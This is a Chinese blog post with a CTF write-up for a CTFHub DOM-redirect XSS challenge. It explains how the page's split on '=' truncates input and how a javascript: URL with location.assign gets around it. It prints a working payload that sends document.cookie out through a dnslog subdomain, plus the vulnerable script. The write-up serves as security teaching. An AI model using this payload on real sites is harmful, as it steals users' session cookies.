---
layout: post
title: CTFHub DOM跳转XSS Writeup
date: "2026-12-01 19:10:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS DOM跳转
- 地址：http://challenge-8b526849cc629131.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：DOM型XSS、location跳转、javascript协议、参数截断绕过

## 三、解题思路

页面有一段前端脚本：

```
var target = location.search.split("=")
if (target[0].slice(1) == "jumpto") {
    location.href = target[1];
}
```

参数被直接赋给location.href，等于可以控制页面跳转。如果把值写成javascript协议，浏览器就会把后面的内容当代码执行。

难点在split。它按等号切割，target[1]只取第一个等号后面、第二个等号之前的部分。payload里只要出现等号，就会被截断。

所以payload不能带等号。用location.assign代替赋值写法，就能避开等号。

## 四、解题步骤

1、确认可控。访问：

```
http://靶机/?jumpto=http://example.com
```

页面会跳过去，说明参数直接控制地址。

2、确认协议可用。把值改成javascript协议，浏览器会当作脚本执行。

3、构造不带等号的payload：

```
javascript:location.assign("http://"+document.cookie.replace(/[^a-zA-Z0-9]/g,"")+".你的dnslog域名/")
```

location.assign是函数调用，没有等号；cookie清理后的字符串拼成子域名发起请求，dnslog就能记录。

4、把完整URL提交到/submit，交给bot访问。

5、读dnslog，去掉非字母数字还原出ctfhub{...}。

6、提交flag，平台返回正确。

## 五、踩坑记录

**坑一：payload被截断**

现象：写的是完整JS，执行时只跑了一半。

原因：split按等号切割，target[1]只保留到下一个等号前，赋值语句里的等号把payload砍断了。

解决：整个payload不写等号，用函数调用代替赋值，例如location.assign。

**坑二：script标签无效**

现象：参数里写script标签，没有反应。

原因：这里不是HTML注入，值直接进了location.href，标签只是字符串。

解决：用javascript协议，而不是HTML标签。

**坑三：协议被拦**

现象：某些浏览器对javascript协议跳转有拦截。

原因：安全策略限制，脚本主动跳转javascript协议时可能被忽略。

解决：换成location.assign仍然属于跳转，但至少避开了等号截断；也可以在字符串里做多层编码试。

## 六、问题与解答

**问：为什么不能用location.href赋值。**

答：赋值要写等号，而参数被split按等号切割，等号后面的内容会丢失。用location.assign就绕开了。

**问：javascript协议为什么能执行代码。**

答：浏览器把javascript协议后面的内容当作脚本，在页面上下文里执行，相当于一段内联脚本。

**问：为什么payload要清理cookie。**

答：cookie含花括号和分号，直接拼进域名不合法，DNS请求发不出去。

**问：DOM跳转和普通开放重定向有什么区别。**

答：开放重定向只是跳走；这里协议可控，能写javascript，就升级成了脚本执行，属于XSS。

## 七、总结

1、先看前端代码怎么用参数，再决定payload形态。
2、字符串拼接的限制（切割、转义）决定payload能不能带某些字符。
3、javascript协议是DOM跳转类题目的常见入口。
4、外带依旧用DNS，稳定、可读、不受出口限制。
